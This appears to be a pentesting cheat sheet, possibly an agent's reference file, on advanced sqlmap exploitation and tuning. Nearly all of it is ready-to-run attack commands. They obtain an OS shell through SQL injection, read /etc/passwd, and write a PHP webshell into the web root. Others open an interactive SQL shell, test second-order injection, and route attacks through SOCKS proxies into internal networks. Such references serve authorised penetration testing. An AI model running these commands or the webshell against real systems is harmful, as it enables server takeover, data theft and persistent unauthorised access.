# sqlmap Advanced Usage - Detailed Commands
## Phase 5: Advanced Exploitation

### OS Shell (Obtaining System Command Execution)

```bash
# Condition: the database user has FILE privilege + a known writable web directory
timeout 480 sqlmap -u 'URL' --os-shell --batch \
    2>&1 | tee /tmp/sqlmap_output.log

# Specify the web root
sqlmap -u 'URL' --os-shell --web-root /var/www/html --batch
```

### File Read/Write

```bash
# Read a file
sqlmap -u 'URL' --file-read=/etc/passwd --batch

# Write a file (upload a webshell)
echo '<?php system($_GET["cmd"]); ?>' > /tmp/shell.php
sqlmap -u 'URL' --file-write=/tmp/shell.php --file-dest=/var/www/html/shell.php --batch
```

### SQL Shell

```bash
# Enter interactive SQL query mode
sqlmap -u 'URL' --sql-shell --batch
```

### Second-Order Injection

```bash
# The injection point and the trigger point differ
# --second-url: visit this URL after injecting to check the result
timeout 480 sqlmap -u 'http://target/register' \
    --data 'username=test&password=pass' \
    --second-url 'http://target/profile' \
    --batch --level 3 \
    2>&1 | tee /tmp/sqlmap_output.log
```

---

## Phase 6: Performance Tuning

```bash
# Multithreading (default 1, raise to 10)
sqlmap -u 'URL' --threads 10 --batch

# Specify the database type (skip fingerprinting)
sqlmap -u 'URL' --dbms mysql --batch

# Specify the injection point (skip testing other parameters)
sqlmap -u 'URL' -p id --batch

# Use a proxy
sqlmap -u 'URL' --proxy http://127.0.0.1:8080 --batch

# Via a SOCKS5 proxy (internal network pentesting)
sqlmap -u 'URL' --proxy socks5://127.0.0.1:1080 --batch

# Custom User-Agent
sqlmap -u 'URL' --user-agent 'Mozilla/5.0' --batch

# Maintain a session
sqlmap -u 'URL' --cookie 'PHPSESSID=xxx' --batch

# Redirects: sqlmap follows redirects by default; to ignore redirects use --ignore-redirects
sqlmap -u 'URL' --ignore-redirects --batch
```
